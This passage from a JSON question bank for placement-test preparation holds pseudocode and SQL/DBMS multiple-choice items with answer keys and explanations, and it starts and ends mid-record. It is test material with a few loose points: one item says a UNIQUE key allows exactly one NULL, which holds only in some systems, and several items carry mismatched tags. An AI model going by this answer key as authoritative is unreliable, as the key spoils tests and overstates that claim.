    "options": [
      {
        "id": "A",
        "text": "34"
      },
      {
        "id": "B",
        "text": "18"
      },
      {
        "id": "C",
        "text": "35"
      },
      {
        "id": "D",
        "text": "8"
      }
    ],
    "correctOption": "A",
    "explanation": "Left shift by 1 position multiplies by 2: 17 * 2 = 34.",
    "keyTakeaway": "Left shift by 1 doubles the integer value.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM"
    ],
    "tags": [
      "pseudocode",
      "accenture",
      "bitwise",
      "q121"
    ]
  },
  {
    "id": 122,
    "topic": "Pseudocode",
    "subtopic": "Bitwise Right Shift by One",
    "difficulty": "Beginner",
    "scenario": "Integer val = 50\nInteger halved = val >> 1",
    "question": "What is the numerical result of 50 >> 1?",
    "options": [
      {
        "id": "A",
        "text": "25"
      },
      {
        "id": "B",
        "text": "24"
      },
      {
        "id": "C",
        "text": "100"
      },
      {
        "id": "D",
        "text": "5"
      }
    ],
    "correctOption": "A",
    "explanation": "Right shift by 1 position divides by 2: 50 / 2 = 25.",
    "keyTakeaway": "Right shift by 1 halves the integer value.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM"
    ],
    "tags": [
      "pseudocode",
      "accenture",
      "bitwise",
      "q122"
    ]
  },
  {
    "id": 123,
    "topic": "Pseudocode",
    "subtopic": "Square Calculation",
    "difficulty": "Intermediate",
    "scenario": "Integer n = 9\nInteger sq = n * n",
    "question": "What is the square of 9?",
    "options": [
      {
        "id": "A",
        "text": "72"
      },
      {
        "id": "B",
        "text": "81"
      },
      {
        "id": "C",
        "text": "90"
      },
      {
        "id": "D",
        "text": "18"
      }
    ],
    "correctOption": "B",
    "explanation": "9 * 9 = 81.",
    "keyTakeaway": "Standard multiplication for squaring.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM"
    ],
    "tags": [
      "pseudocode",
      "accenture",
      "bitwise",
      "q123"
    ]
  },
  {
    "id": 124,
    "topic": "Pseudocode",
    "subtopic": "Absolute Difference",
    "difficulty": "Beginner",
    "scenario": "Integer a = 15, b = 27\nInteger diff = abs(a - b)",
    "question": "What is the absolute difference between 15 and 27?",
    "options": [
      {
        "id": "A",
        "text": "-12"
      },
      {
        "id": "B",
        "text": "12"
      },
      {
        "id": "C",
        "text": "42"
      },
      {
        "id": "D",
        "text": "15"
      }
    ],
    "correctOption": "B",
    "explanation": "|15 - 27| = |-12| = 12.",
    "keyTakeaway": "Absolute value function removes negative signs.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM"
    ],
    "tags": [
      "pseudocode",
      "accenture",
      "bitwise",
      "q124"
    ]
  },
  {
    "id": 125,
    "topic": "Pseudocode",
    "subtopic": "Loop Break Statement",
    "difficulty": "Intermediate",
    "scenario": "Integer sum = 0\nFor i = 1 to 10\n    If (i == 4) Break\n    sum = sum + i\nEnd For",
    "question": "What is the value of sum when the loop breaks at i = 4?",
    "options": [
      {
        "id": "A",
        "text": "6"
      },
      {
        "id": "B",
        "text": "10"
      },
      {
        "id": "C",
        "text": "15"
      },
      {
        "id": "D",
        "text": "55"
      }
    ],
    "correctOption": "A",
    "explanation": "i=1: sum=1. i=2: sum=3. i=3: sum=6. At i=4 loop breaks. sum = 6.",
    "keyTakeaway": "Break terminates the loop immediately without executing remaining iterations.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM"
    ],
    "tags": [
      "pseudocode",
      "accenture",
      "bitwise",
      "q125"
    ]
  },
  {
    "id": 126,
    "topic": "Pseudocode",
    "subtopic": "Prefix Decrement",
    "difficulty": "Beginner",
    "scenario": "Integer x = 10\nInteger y = --x",
    "question": "What are the values of x and y after the prefix decrement?",
    "options": [
      {
        "id": "A",
        "text": "x = 9, y = 9"
      },
      {
        "id": "B",
        "text": "x = 9, y = 10"
      },
      {
        "id": "C",
        "text": "x = 10, y = 9"
      },
      {
        "id": "D",
        "text": "x = 8, y = 9"
      }
    ],
    "correctOption": "A",
    "explanation": "Prefix decrement decrements x to 9 and returns 9. Both x and y are 9.",
    "keyTakeaway": "Prefix operator decrements before assigning.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM"
    ],
    "tags": [
      "pseudocode",
      "accenture",
      "bitwise",
      "q126"
    ]
  },
  {
    "id": 127,
    "topic": "Pseudocode",
    "subtopic": "Postfix Decrement",
    "difficulty": "Intermediate",
    "scenario": "Integer x = 10\nInteger y = x--",
    "question": "What are the values of x and y after the postfix decrement?",
    "options": [
      {
        "id": "A",
        "text": "x = 9, y = 9"
      },
      {
        "id": "B",
        "text": "x = 9, y = 10"
      },
      {
        "id": "C",
        "text": "x = 10, y = 9"
      },
      {
        "id": "D",
        "text": "x = 10, y = 10"
      }
    ],
    "correctOption": "B",
    "explanation": "Postfix decrement returns the old value 10 for y, then decrements x to 9.",
    "keyTakeaway": "Postfix returns old value before decrementing.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM"
    ],
    "tags": [
      "pseudocode",
      "accenture",
      "bitwise",
      "q127"
    ]
  },
  {
    "id": 128,
    "topic": "Pseudocode",
    "subtopic": "Bitwise XOR Inversion Test",
    "difficulty": "Beginner",
    "scenario": "Integer n = 15 // binary 00001111\nInteger mask = 15\nInteger res = n ^ mask",
    "question": "What is the result of XORing 15 with 15?",
    "options": [
      {
        "id": "A",
        "text": "15"
      },
      {
        "id": "B",
        "text": "0"
      },
      {
        "id": "C",
        "text": "30"
      },
      {
        "id": "D",
        "text": "1"
      }
    ],
    "correctOption": "B",
    "explanation": "XOR of identical bit patterns produces all 0 bits: 15 ^ 15 = 0.",
    "keyTakeaway": "Any number XORed with itself is 0.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM"
    ],
    "tags": [
      "pseudocode",
      "accenture",
      "bitwise",
      "q128"
    ]
  },
  {
    "id": 129,
    "topic": "Pseudocode",
    "subtopic": "Bitwise OR Identity",
    "difficulty": "Intermediate",
    "scenario": "Integer val = 23\nInteger res = val | 0",
    "question": "What is the result of evaluating 23 | 0?",
    "options": [
      {
        "id": "A",
        "text": "0"
      },
      {
        "id": "B",
        "text": "23"
      },
      {
        "id": "C",
        "text": "1"
      },
      {
        "id": "D",
        "text": "-23"
      }
    ],
    "correctOption": "B",
    "explanation": "Bitwise OR with 0 preserves all original bits: x | 0 = x.",
    "keyTakeaway": "OR with 0 leaves the original number unchanged.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM"
    ],
    "tags": [
      "pseudocode",
      "accenture",
      "bitwise",
      "q129"
    ]
  },
  {
    "id": 130,
    "topic": "Pseudocode",
    "subtopic": "Bitwise AND with All Ones",
    "difficulty": "Beginner",
    "scenario": "Integer val = 45\nInteger res = val & (~0)",
    "question": "What is the result of ANDing an integer with all 1 bits (~0)?",
    "options": [
      {
        "id": "A",
        "text": "0"
      },
      {
        "id": "B",
        "text": "45"
      },
      {
        "id": "C",
        "text": "~0"
      },
      {
        "id": "D",
        "text": "-1"
      }
    ],
    "correctOption": "B",
    "explanation": "All 1s (~0) preserves every bit in a bitwise AND operation.",
    "keyTakeaway": "AND with ~0 preserves all bits.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM"
    ],
    "tags": [
      "pseudocode",
      "accenture",
      "bitwise",
      "q130"
    ]
  },
  {
    "id": 131,
    "topic": "Pseudocode",
    "subtopic": "GCD of Two Numbers",
    "difficulty": "Intermediate",
    "scenario": "Function gcd(a, b)\n    While (b != 0)\n        t = b\n        b = a mod b\n        a = t\n    End While\n    Return a\nEnd Function",
    "question": "What is the greatest common divisor gcd(24, 36)?",
    "options": [
      {
        "id": "A",
        "text": "6"
      },
      {
        "id": "B",
        "text": "12"
      },
      {
        "id": "C",
        "text": "18"
      },
      {
        "id": "D",
        "text": "24"
      }
    ],
    "correctOption": "B",
    "explanation": "Euclidean algorithm: gcd(24, 36) -> gcd(36, 24) -> gcd(24, 12) -> gcd(12, 0) = 12.",
    "keyTakeaway": "Euclidean algorithm finds GCD using successive modulo.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM"
    ],
    "tags": [
      "pseudocode",
      "accenture",
      "bitwise",
      "q131"
    ]
  },
  {
    "id": 132,
    "topic": "Pseudocode",
    "subtopic": "LCM from GCD",
    "difficulty": "Beginner",
    "scenario": "Integer a = 4, b = 6, gcd_val = 2\nInteger lcm = (a * b) / gcd_val",
    "question": "What is the least common multiple of 4 and 6?",
    "options": [
      {
        "id": "A",
        "text": "24"
      },
      {
        "id": "B",
        "text": "12"
      },
      {
        "id": "C",
        "text": "8"
      },
      {
        "id": "D",
        "text": "18"
      }
    ],
    "correctOption": "B",
    "explanation": "LCM = (4 * 6) / 2 = 24 / 2 = 12.",
    "keyTakeaway": "Formula: LCM(a, b) = (a * b) / GCD(a, b).",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM"
    ],
    "tags": [
      "pseudocode",
      "accenture",
      "bitwise",
      "q132"
    ]
  },
  {
    "id": 133,
    "topic": "Pseudocode",
    "subtopic": "Nested Loop Complexity",
    "difficulty": "Intermediate",
    "scenario": "Integer counter = 0\nFor i = 1 to N\n    For j = 1 to N\n        counter = counter + 1\n    End For\nEnd For",
    "question": "What is the asymptotic time complexity of these nested loops in terms of N?",
    "options": [
      {
        "id": "A",
        "text": "O(N)"
      },
      {
        "id": "B",
        "text": "O(N^2)"
      },
      {
        "id": "C",
        "text": "O(N log N)"
      },
      {
        "id": "D",
        "text": "O(1)"
      }
    ],
    "correctOption": "B",
    "explanation": "The inner loop runs N times for each of the N outer loop iterations: N * N = O(N^2).",
    "keyTakeaway": "Nested loops of size N yield O(N^2) complexity.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM"
    ],
    "tags": [
      "pseudocode",
      "accenture",
      "bitwise",
      "q133"
    ]
  },
  {
    "id": 134,
    "topic": "Pseudocode",
    "subtopic": "Logarithmic Loop Complexity",
    "difficulty": "Beginner",
    "scenario": "Integer k = 1\nWhile (k < N)\n    k = k * 2\nEnd While",
    "question": "What is the time complexity of the doubling while loop in terms of N?",
    "options": [
      {
        "id": "A",
        "text": "O(N)"
      },
      {
        "id": "B",
        "text": "O(log N)"
      },
      {
        "id": "C",
        "text": "O(N^2)"
      },
      {
        "id": "D",
        "text": "O(1)"
      }
    ],
    "correctOption": "B",
    "explanation": "Doubling k each step means k reaches N in log2(N) steps: O(log N).",
    "keyTakeaway": "Doubling the loop variable yields O(log N) iterations.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM"
    ],
    "tags": [
      "pseudocode",
      "accenture",
      "bitwise",
      "q134"
    ]
  },
  {
    "id": 135,
    "topic": "Pseudocode",
    "subtopic": "Array Sum Accumulation",
    "difficulty": "Intermediate",
    "scenario": "Array vals = [2, 4, 6, 8]\nInteger total = 0\nFor i = 0 to 3\n    total = total + vals[i]\nEnd For",
    "question": "What is the sum of all elements in the array [2, 4, 6, 8]?",
    "options": [
      {
        "id": "A",
        "text": "18"
      },
      {
        "id": "B",
        "text": "20"
      },
      {
        "id": "C",
        "text": "22"
      },
      {
        "id": "D",
        "text": "24"
      }
    ],
    "correctOption": "B",
    "explanation": "2 + 4 + 6 + 8 = 20.",
    "keyTakeaway": "Linear accumulation of array elements.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM"
    ],
    "tags": [
      "pseudocode",
      "accenture",
      "bitwise",
      "q135"
    ]
  },
  {
    "id": 136,
    "topic": "Pseudocode",
    "subtopic": "Find Maximum Element",
    "difficulty": "Beginner",
    "scenario": "Array nums = [14, 28, 9, 35, 21]\nInteger mx = nums[0]\nFor i = 1 to 4\n    If (nums[i] > mx) mx = nums[i]\nEnd For",
    "question": "What is the maximum value identified in the array?",
    "options": [
      {
        "id": "A",
        "text": "28"
      },
      {
        "id": "B",
        "text": "35"
      },
      {
        "id": "C",
        "text": "21"
      },
      {
        "id": "D",
        "text": "14"
      }
    ],
    "correctOption": "B",
    "explanation": "The largest value in [14, 28, 9, 35, 21] is 35.",
    "keyTakeaway": "Standard linear scan for maximum value.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM"
    ],
    "tags": [
      "pseudocode",
      "accenture",
      "bitwise",
      "q136"
    ]
  },
  {
    "id": 137,
    "topic": "Pseudocode",
    "subtopic": "Find Minimum Element",
    "difficulty": "Intermediate",
    "scenario": "Array nums = [45, 12, 78, 3, 29]\nInteger mn = nums[0]\nFor i = 1 to 4\n    If (nums[i] < mn) mn = nums[i]\nEnd For",
    "question": "What is the minimum value identified in the array?",
    "options": [
      {
        "id": "A",
        "text": "12"
      },
      {
        "id": "B",
        "text": "3"
      },
      {
        "id": "C",
        "text": "45"
      },
      {
        "id": "D",
        "text": "29"
      }
    ],
    "correctOption": "B",
    "explanation": "The smallest value in [45, 12, 78, 3, 29] is 3.",
    "keyTakeaway": "Standard linear scan for minimum value.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM"
    ],
    "tags": [
      "pseudocode",
      "accenture",
      "bitwise",
      "q137"
    ]
  },
  {
    "id": 138,
    "topic": "Pseudocode",
    "subtopic": "Even Count in Array",
    "difficulty": "Beginner",
    "scenario": "Array arr = [1, 2, 3, 4, 5, 6, 7, 8]\nInteger even_cnt = 0\nFor i = 0 to 7\n    If (arr[i] mod 2 == 0) even_cnt = even_cnt + 1\nEnd For",
    "question": "How many even numbers exist in the array [1..8]?",
    "options": [
      {
        "id": "A",
        "text": "3"
      },
      {
        "id": "B",
        "text": "4"
      },
      {
        "id": "C",
        "text": "5"
      },
      {
        "id": "D",
        "text": "2"
      }
    ],
    "correctOption": "B",
    "explanation": "Even numbers are 2, 4, 6, 8 (total 4).",
    "keyTakeaway": "Counting elements that satisfy modulo 2 == 0.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM"
    ],
    "tags": [
      "pseudocode",
      "accenture",
      "bitwise",
      "q138"
    ]
  },
  {
    "id": 139,
    "topic": "Pseudocode",
    "subtopic": "Odd Count in Array",
    "difficulty": "Intermediate",
    "scenario": "Array arr = [10, 15, 20, 25, 30, 35]\nInteger odd_cnt = 0\nFor i = 0 to 5\n    If (arr[i] mod 2 != 0) odd_cnt = odd_cnt + 1\nEnd For",
    "question": "How many odd numbers exist in the array?",
    "options": [
      {
        "id": "A",
        "text": "2"
      },
      {
        "id": "B",
        "text": "3"
      },
      {
        "id": "C",
        "text": "4"
      },
      {
        "id": "D",
        "text": "1"
      }
    ],
    "correctOption": "B",
    "explanation": "Odd numbers are 15, 25, 35 (total 3).",
    "keyTakeaway": "Modulo 2 != 0 filters odd numbers.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM"
    ],
    "tags": [
      "pseudocode",
      "accenture",
      "bitwise",
      "q139"
    ]
  },
  {
    "id": 140,
    "topic": "Pseudocode",
    "subtopic": "Linear Search Target",
    "difficulty": "Beginner",
    "scenario": "Array A = [11, 22, 33, 44, 55]\nInteger target = 33, found_idx = -1\nFor i = 0 to 4\n    If (A[i] == target) { found_idx = i; Break; }\nEnd For",
    "question": "At what index is target 33 found in the array?",
    "options": [
      {
        "id": "A",
        "text": "1"
      },
      {
        "id": "B",
        "text": "2"
      },
      {
        "id": "C",
        "text": "3"
      },
      {
        "id": "D",
        "text": "-1"
      }
    ],
    "correctOption": "B",
    "explanation": "33 is at index 2 in 0-based indexing (11 is 0, 22 is 1, 33 is 2).",
    "keyTakeaway": "Linear search identifies the index of the first match.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM"
    ],
    "tags": [
      "pseudocode",
      "accenture",
      "bitwise",
      "q140"
    ]
  },
  {
    "id": 141,
    "topic": "Pseudocode",
    "subtopic": "String Concatenation Length",
    "difficulty": "Intermediate",
    "scenario": "String a = 'Tech', b = 'Prep'\nString c = a + b",
    "question": "What is the length of the concatenated string 'TechPrep'?",
    "options": [
      {
        "id": "A",
        "text": "7"
      },
      {
        "id": "B",
        "text": "8"
      },
      {
        "id": "C",
        "text": "9"
      },
      {
        "id": "D",
        "text": "4"
      }
    ],
    "correctOption": "B",
    "explanation": "'Tech' (4) + 'Prep' (4) = 'TechPrep' (8 characters).",
    "keyTakeaway": "String concatenation merges strings without delimiters.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM"
    ],
    "tags": [
      "pseudocode",
      "accenture",
      "bitwise",
      "q141"
    ]
  },
  {
    "id": 142,
    "topic": "Pseudocode",
    "subtopic": "Boolean AND Logic",
    "difficulty": "Beginner",
    "scenario": "Boolean a = True, b = False\nBoolean c = a AND b",
    "question": "What is the truth value of True AND False?",
    "options": [
      {
        "id": "A",
        "text": "True"
      },
      {
        "id": "B",
        "text": "False"
      },
      {
        "id": "C",
        "text": "1"
      },
      {
        "id": "D",
        "text": "Null"
      }
    ],
    "correctOption": "B",
    "explanation": "AND requires both operands to be True. Since b is False, the result is False.",
    "keyTakeaway": "Logical AND returns True only if both operands are True.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM"
    ],
    "tags": [
      "pseudocode",
      "accenture",
      "bitwise",
      "q142"
    ]
  },
  {
    "id": 143,
    "topic": "Pseudocode",
    "subtopic": "Boolean OR Logic",
    "difficulty": "Intermediate",
    "scenario": "Boolean a = True, b = False\nBoolean c = a OR b",
    "question": "What is the truth value of True OR False?",
    "options": [
      {
        "id": "A",
        "text": "True"
      },
      {
        "id": "B",
        "text": "False"
      },
      {
        "id": "C",
        "text": "0"
      },
      {
        "id": "D",
        "text": "Null"
      }
    ],
    "correctOption": "A",
    "explanation": "OR requires at least one operand to be True. Since a is True, the result is True.",
    "keyTakeaway": "Logical OR returns True if any operand is True.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM"
    ],
    "tags": [
      "pseudocode",
      "accenture",
      "bitwise",
      "q143"
    ]
  },
  {
    "id": 144,
    "topic": "Pseudocode",
    "subtopic": "Exclusive OR Boolean",
    "difficulty": "Beginner",
    "scenario": "Boolean a = True, b = True\nBoolean c = a XOR b",
    "question": "What is the truth value of True XOR True?",
    "options": [
      {
        "id": "A",
        "text": "True"
      },
      {
        "id": "B",
        "text": "False"
      },
      {
        "id": "C",
        "text": "1"
      },
      {
        "id": "D",
        "text": "Null"
      }
    ],
    "correctOption": "B",
    "explanation": "XOR returns True when inputs are different. When both inputs are True, XOR is False.",
    "keyTakeaway": "Boolean XOR is True only when operands differ.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM"
    ],
    "tags": [
      "pseudocode",
      "accenture",
      "bitwise",
      "q144"
    ]
  },
  {
    "id": 145,
    "topic": "Pseudocode",
    "subtopic": "Sum of First N Numbers",
    "difficulty": "Intermediate",
    "scenario": "Integer N = 10\nInteger sum = (N * (N + 1)) / 2",
    "question": "What is the sum of the first 10 positive integers (1 + 2 + ... + 10)?",
    "options": [
      {
        "id": "A",
        "text": "45"
      },
      {
        "id": "B",
        "text": "55"
      },
      {
        "id": "C",
        "text": "50"
      },
      {
        "id": "D",
        "text": "60"
      }
    ],
    "correctOption": "B",
    "explanation": "Formula: (10 * 11) / 2 = 110 / 2 = 55.",
    "keyTakeaway": "Gauss formula for sum of first N positive integers: N(N+1)/2.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM"
    ],
    "tags": [
      "pseudocode",
      "accenture",
      "bitwise",
      "q145"
    ]
  },
  {
    "id": 146,
    "topic": "Pseudocode",
    "subtopic": "Sum of Squares",
    "difficulty": "Beginner",
    "scenario": "Integer N = 3\nInteger sum_sq = (N * (N + 1) * (2*N + 1)) / 6",
    "question": "What is the sum of squares of the first 3 integers (1^2 + 2^2 + 3^2)?",
    "options": [
      {
        "id": "A",
        "text": "12"
      },
      {
        "id": "B",
        "text": "14"
      },
      {
        "id": "C",
        "text": "16"
      },
      {
        "id": "D",
        "text": "18"
      }
    ],
    "correctOption": "B",
    "explanation": "1 + 4 + 9 = 14. Formula: (3 * 4 * 7) / 6 = 84 / 6 = 14.",
    "keyTakeaway": "Formula for sum of squares: N(N+1)(2N+1)/6.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM"
    ],
    "tags": [
      "pseudocode",
      "accenture",
      "bitwise",
      "q146"
    ]
  },
  {
    "id": 147,
    "topic": "Pseudocode",
    "subtopic": "Check Palindrome String",
    "difficulty": "Intermediate",
    "scenario": "String s = 'radar'\nBoolean is_palin = (s == reverse(s))",
    "question": "Is the word 'radar' equal to its reverse?",
    "options": [
      {
        "id": "A",
        "text": "True"
      },
      {
        "id": "B",
        "text": "False"
      },
      {
        "id": "C",
        "text": "Error"
      },
      {
        "id": "D",
        "text": "Null"
      }
    ],
    "correctOption": "A",
    "explanation": "'radar' reversed is 'radar'. Thus is_palin is True.",
    "keyTakeaway": "A palindrome reads identical forwards and backwards.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM"
    ],
    "tags": [
      "pseudocode",
      "accenture",
      "bitwise",
      "q147"
    ]
  },
  {
    "id": 148,
    "topic": "Pseudocode",
    "subtopic": "Check Anagram Property",
    "difficulty": "Beginner",
    "scenario": "String s1 = 'listen', s2 = 'silent'\nBoolean is_anagram = (sort(s1) == sort(s2))",
    "question": "Are 'listen' and 'silent' valid anagrams?",
    "options": [
      {
        "id": "A",
        "text": "True"
      },
      {
        "id": "B",
        "text": "False"
      },
      {
        "id": "C",
        "text": "Error"
      },
      {
        "id": "D",
        "text": "Null"
      }
    ],
    "correctOption": "A",
    "explanation": "Both strings have identical characters with same frequencies: 'eilnst'.",
    "keyTakeaway": "Anagrams contain identical character frequencies.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM"
    ],
    "tags": [
      "pseudocode",
      "accenture",
      "bitwise",
      "q148"
    ]
  },
  {
    "id": 149,
    "topic": "Pseudocode",
    "subtopic": "Queue Enqueue Dequeue Order",
    "difficulty": "Intermediate",
    "scenario": "Queue Q\nQ.enqueue(10)\nQ.enqueue(20)\nInteger val = Q.dequeue()",
    "question": "What value is returned by Q.dequeue() under FIFO rules?",
    "options": [
      {
        "id": "A",
        "text": "20"
      },
      {
        "id": "B",
        "text": "10"
      },
      {
        "id": "C",
        "text": "30"
      },
      {
        "id": "D",
        "text": "0"
      }
    ],
    "correctOption": "B",
    "explanation": "Queues follow First-In, First-Out (FIFO). The first element enqueued (10) is dequeued first.",
    "keyTakeaway": "Queues strictly operate under FIFO (First-In First-Out) discipline.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM"
    ],
    "tags": [
      "pseudocode",
      "accenture",
      "bitwise",
      "q149"
    ]
  },
  {
    "id": 150,
    "topic": "Pseudocode",
    "subtopic": "Stack Push Pop Order",
    "difficulty": "Beginner",
    "scenario": "Stack S\nS.push(10)\nS.push(20)\nInteger val = S.pop()",
    "question": "What value is returned by S.pop() under LIFO rules?",
    "options": [
      {
        "id": "A",
        "text": "10"
      },
      {
        "id": "B",
        "text": "20"
      },
      {
        "id": "C",
        "text": "30"
      },
      {
        "id": "D",
        "text": "0"
      }
    ],
    "correctOption": "B",
    "explanation": "Stacks follow Last-In, First-Out (LIFO). The most recently pushed element (20) is popped first.",
    "keyTakeaway": "Stacks strictly operate under LIFO (Last-In First-Out) discipline.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM"
    ],
    "tags": [
      "pseudocode",
      "accenture",
      "bitwise",
      "q150"
    ]
  },
  {
    "id": 151,
    "topic": "SQL & DBMS",
    "subtopic": "Joins",
    "difficulty": "Intermediate",
    "scenario": "Database Management System Assessment (Q151): Left join query execution",
    "question": "Which SQL join type ensures all rows from the left table appear even with no matches in the right table?",
    "options": [
      {
        "id": "A",
        "text": "INNER JOIN"
      },
      {
        "id": "B",
        "text": "LEFT JOIN"
      },
      {
        "id": "C",
        "text": "RIGHT JOIN"
      },
      {
        "id": "D",
        "text": "CROSS JOIN"
      }
    ],
    "correctOption": "B",
    "explanation": "LEFT JOIN returns all rows from the left table and matched rows from the right table, filling NULLs where no match exists.",
    "keyTakeaway": "LEFT JOIN retains all left table rows unconditionally.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "sql",
      "dbms",
      "database",
      "q151"
    ]
  },
  {
    "id": 152,
    "topic": "SQL & DBMS",
    "subtopic": "Filtering Aggregates",
    "difficulty": "Beginner",
    "scenario": "Database Management System Assessment (Q152): Grouping with average filter",
    "question": "Which clause must be used to filter groups based on aggregate results like AVG(salary) > 50000?",
    "options": [
      {
        "id": "A",
        "text": "WHERE"
      },
      {
        "id": "B",
        "text": "HAVING"
      },
      {
        "id": "C",
        "text": "ORDER BY"
      },
      {
        "id": "D",
        "text": "GROUP BY"
      }
    ],
    "correctOption": "B",
    "explanation": "HAVING filters aggregated groups after GROUP BY; WHERE filters individual rows before aggregation.",
    "keyTakeaway": "Use HAVING for aggregate conditions and WHERE for row-level conditions.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "sql",
      "dbms",
      "database",
      "q152"
    ]
  },
  {
    "id": 153,
    "topic": "SQL & DBMS",
    "subtopic": "ACID Properties",
    "difficulty": "Intermediate",
    "scenario": "Database Management System Assessment (Q153): Transaction rollback on failure",
    "question": "Which ACID property guarantees that all operations in a transaction succeed, or none take effect?",
    "options": [
      {
        "id": "A",
        "text": "Atomicity"
      },
      {
        "id": "B",
        "text": "Consistency"
      },
      {
        "id": "C",
        "text": "Isolation"
      },
      {
        "id": "D",
        "text": "Durability"
      }
    ],
    "correctOption": "A",
    "explanation": "Atomicity guarantees the 'all-or-nothing' property of transactions.",
    "keyTakeaway": "Atomicity ensures all-or-nothing execution.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "sql",
      "dbms",
      "database",
      "q153"
    ]
  },
  {
    "id": 154,
    "topic": "SQL & DBMS",
    "subtopic": "Key Constraints",
    "difficulty": "Beginner",
    "scenario": "Database Management System Assessment (Q154): Primary Key vs Unique Key",
    "question": "What is the key difference between PRIMARY KEY and UNIQUE constraints in standard SQL?",
    "options": [
      {
        "id": "A",
        "text": "Primary key allows NULLs"
      },
      {
        "id": "B",
        "text": "Table can have multiple primary keys"
      },
      {
        "id": "C",
        "text": "Primary key rejects NULLs; unique key allows one NULL value"
      },
      {
        "id": "D",
        "text": "Unique keys cannot be indexed"
      }
    ],
    "correctOption": "C",
    "explanation": "A table can only have one PRIMARY KEY (no NULLs); it can have multiple UNIQUE keys (allows NULL).",
    "keyTakeaway": "Primary Key rejects all NULLs; Unique Key allows one NULL.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "sql",
      "dbms",
      "database",
      "q154"
    ]
  },
  {
    "id": 155,
    "topic": "SQL & DBMS",
    "subtopic": "Normalization",
    "difficulty": "Intermediate",
    "scenario": "Database Management System Assessment (Q155): Second Normal Form requirement",
    "question": "A non-prime attribute depending on only part of a composite primary key violates which normal form?",
    "options": [
      {
        "id": "A",
        "text": "1NF"
      },
      {
        "id": "B",
        "text": "2NF"
      },
      {
        "id": "C",
        "text": "3NF"
      },
      {
        "id": "D",
        "text": "BCNF"
      }
    ],
    "correctOption": "B",
    "explanation": "2NF eliminates partial functional dependencies on composite candidate keys.",
    "keyTakeaway": "2NF eliminates partial dependency on composite candidate keys.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "sql",
      "dbms",
      "database",
      "q155"
    ]
  },
  {
    "id": 156,
    "topic": "SQL & DBMS",
    "subtopic": "Normalization",
    "difficulty": "Beginner",
    "scenario": "Database Management System Assessment (Q156): Third Normal Form requirement",
    "question": "Eliminating transitive dependencies (where non-key attribute determines another non-key) achieves which normal form?",
    "options": [
      {
        "id": "A",
        "text": "1NF"
      },
      {
        "id": "B",
        "text": "2NF"
      },
      {
        "id": "C",
        "text": "3NF"
      },
      {
        "id": "D",
        "text": "4NF"
      }
    ],
    "correctOption": "C",
    "explanation": "3NF requires a relation to be in 2NF with no transitive dependencies among non-prime attributes.",
    "keyTakeaway": "3NF removes transitive dependencies (X -> Y -> Z).",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "sql",
      "dbms",
      "database",
      "q156"
    ]
  },
  {
    "id": 157,
    "topic": "SQL & DBMS",
    "subtopic": "Indexing",
    "difficulty": "Intermediate",
    "scenario": "Database Management System Assessment (Q157): Physical order of records",
    "question": "Which type of index dictates the physical storage order of data rows on disk in a database table?",
    "options": [
      {
        "id": "A",
        "text": "Non-Clustered Index"
      },
      {
        "id": "B",
        "text": "Clustered Index"
      },
      {
        "id": "C",
        "text": "Bitmap Index"
      },
      {
        "id": "D",
        "text": "Full-Text Index"
      }
    ],
    "correctOption": "B",
    "explanation": "A clustered index determines the physical order of data in the table, hence only one can exist per table.",
    "keyTakeaway": "Only 1 Clustered Index exists per table as it defines physical disk layout.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "sql",
      "dbms",
      "database",
      "q157"
    ]
  },
  {
    "id": 158,
    "topic": "SQL & DBMS",
    "subtopic": "Aggregates and NULLs",
    "difficulty": "Beginner",
    "scenario": "Database Management System Assessment (Q158): COUNT behaviour with nulls",
    "question": "A table has 5 rows: 10, 20, NULL, 30, NULL. What does SELECT COUNT(*), COUNT(col) return?",
    "options": [
      {
        "id": "A",
        "text": "5, 5"
      },
      {
        "id": "B",
        "text": "5, 3"
      },
      {
        "id": "C",
        "text": "3, 3"
      },
      {
        "id": "D",
